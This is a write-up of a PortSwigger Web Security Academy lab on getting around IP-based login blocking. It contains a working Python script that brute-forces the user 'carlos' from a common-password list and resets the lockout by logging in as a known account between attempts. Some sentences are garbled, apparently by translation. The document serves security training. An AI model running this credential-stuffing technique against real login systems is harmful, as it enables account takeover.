---
title: "Broken Brute-Force Protection with IP-Based Blocking | PortSwigger"
description: >-
  Broken Brute-Force Protection with IP-Based Blocking notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Broken Brute-Force Protection with IP-Based Blocking

### Broken Brute-force Protection, IP Block

This lab has a logical flaw in its protection against brute force attacks. /
The goal is to **strengthen the victim's password** and then log in to his account.

* **Provided credentials:** wiener / peter
* **User name of victim:** carlos

{% embed URL="https://portswigger.net/web-security/authentication/auth-lab-passwords" %}

#### Observation of the Blocking Mechanism

Testing several combinations for the  carlos  user shows that, after **three incorrect attempts**, the application displays:

> _You have made too many incorrect login attempts. Please try again in 1 minute(s)._

The site therefore applies a **block based on IP address** after several consecutive failures.

<figure><img src="../../.gitbook/assets/{CFB5F2FB-FF81-4BA4-BA1D-90CA69F6B159}.png" alt=""><figcaption></figcaption></figure>

### Contouring IP Blocking

To circumvent this protection, a logical flaw is exploited:

* We send **two** invalid attempts for  carlos.

<figure><img src="../../.gitbook/assets/{61BF2B62-B49C-48C4-8F6C-B90DECD7A7E0}.png" alt=""><figcaption></figcaption></figure>

* At the **third** attempt, we send a valid** authentication, but with  wiener IDs: peter.
* As this connection succeeds, the system ** resets the chess counter** for this IP address.

### Python Script Used

The following script automates the attack by testing two passwords for  carlos  and then reset the counter via a successful connection as  wiener:

```python
import requests
import time

url = "https://0a19006903c3409a83f97eef000a00be.web-security-academy.net/login"
session_cookie = "7iUGnIrXGPogHTIfzuPfAC89Jel0jghh"

passwords = [
    "123456", "password", "12345678", "qwerty", "123456789", "12345", "1234",
    "111111", "1234567", "dragon", "123123", "baseball", "abc123", "football",
    "monkey", "letmein", "shadow", "master", "666666", "qwertyuiop", "123321",
    "mustang", "1234567890", "michael", "654321", "superman", "1qaz2wsx",
    "7777777", "121212", "000000", "qazwsx", "123qwe", "killer", "trustno1",
    "jordan", "jennifer", "zxcvbnm", "asdfgh", "hunter", "buster", "soccer",
    "harley", "batman", "andrew", "tigger", "sunshine", "iloveyou", "2000",
    "charlie", "robert", "thomas", "hockey", "ranger", "daniel", "starwars",
    "klaster", "112233", "george", "computer", "michelle", "jessica", "pepper",
    "1111", "zxcvbn", "555555", "11111111", "131313", "freedom", "777777",
    "pass", "maggie", "159753", "aaaaaa", "ginger", "princess", "joshua",
    "cheese", "amanda", "summer", "love", "ashley", "nicole", "chelsea",
    "biteme", "matthew", "access", "yankees", "987654321", "dallas", "austin",
    "thunder", "taylor", "matrix", "mobilemail", "mom", "monitor", "monitoring",
    "montana", "moon", "moscow"
]

session = requests.Session()

def login(username, password):
    headers = {'Cookie': f'session={session_cookie}'}
    data = {'username': username, 'password': password}
    return session.post(url, headers=headers, data=data, allow_redirects=False)

for i in range(0, len(passwords), 2):
    batch = passwords[i:i+2]

    for password in batch:
        print(f"Trying carlos:{password}")
        response = login("carlos", password)

        if response.status_code == 302:
            print(f"PASSWORD FOUND! carlos:{password}")
            exit()

    if i + 2 < len(passwords):
        print("Resetting with wiener:peter")
        login("wiener", "peter")
        time.sleep(1)

print("Password not found")
```

The correct password for  carlos  discovered via attack is:

> **michelle**

<figure><img src="../../.gitbook/assets/{ADE9E795-8DC3-45C6-9A31-D98A8A63F14D}.png" alt=""><figcaption></figcaption></figure>
